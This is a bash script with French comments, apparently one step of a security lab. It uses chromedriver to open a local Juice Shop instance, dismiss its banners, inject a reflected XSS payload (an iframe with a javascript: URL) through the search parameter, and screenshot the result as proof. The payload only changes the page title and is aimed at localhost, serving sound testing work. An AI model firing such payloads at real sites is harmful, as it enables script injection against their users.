#!/bin/bash
# 11 — capture navigateur de la preuve XSS, bannière d’accueil masquée.
set -euo pipefail
B=http://127.0.0.1:3000
CD=http://127.0.0.1:9515
OUT=${1:-/root/xss-juice.png}
CHROME_PID=""
cleanup() {
    [ -n "${SID:-}" ] && curl -s -X DELETE "$CD/session/$SID" >/dev/null 2>&1 || true
    [ -n "$CHROME_PID" ] && kill "$CHROME_PID" 2>/dev/null || true
}
trap cleanup EXIT

pkill -x chromedriver 2>/dev/null || true
chromedriver --port=9515 >/tmp/chromedriver.log 2>&1 &
CHROME_PID=$!
for i in $(seq 1 20); do
    curl -s -o /dev/null "$CD/status" && break
    sleep 0.5
done
SID=$(curl -s -X POST "$CD/session" -H 'Content-Type: application/json' \
    -d '{"capabilities":{"alwaysMatch":{"browserName":"chrome","goog:chromeOptions":{"args":["--headless=new","--no-sandbox","--disable-gpu","--window-size=1280,800"]}}}}' \
    | jq -r '.value.sessionId')

curl -s -X POST "$CD/session/$SID/url" -H 'Content-Type: application/json' \
    -d "{\"url\":\"$B/\"}" >/dev/null
sleep 2
curl -s -X POST "$CD/session/$SID/execute/sync" -H 'Content-Type: application/json' \
    -d '{"script":"localStorage.setItem(\"welcomebanner_status\",\"dismiss\"); localStorage.setItem(\"cookieconsent_status\",\"dismiss\"); return true;","args":[]}' \
    >/dev/null

PAYLOAD=$(python3 - <<'PY'
import urllib.parse
q = '<iframe src="javascript:parent.document.title=\'XSS-PROUVE\';document.write(\'<h1 style=color:red>XSS-PROUVE</h1>\')">'
print(urllib.parse.quote(q, safe=''))
PY
)
curl -s -X POST "$CD/session/$SID/url" -H 'Content-Type: application/json' \
    -d "{\"url\":\"$B/#/search?q=$PAYLOAD\"}" >/dev/null
sleep 3
TITRE=$(curl -s "$CD/session/$SID/title" | jq -r '.value')
printf 'titre après chargement : %s\n' "$TITRE"
curl -s "$CD/session/$SID/screenshot" | jq -r '.value' | base64 -d > "$OUT"
printf 'capture : %s (%s octets)\n' "$OUT" "$(stat -c%s "$OUT")"
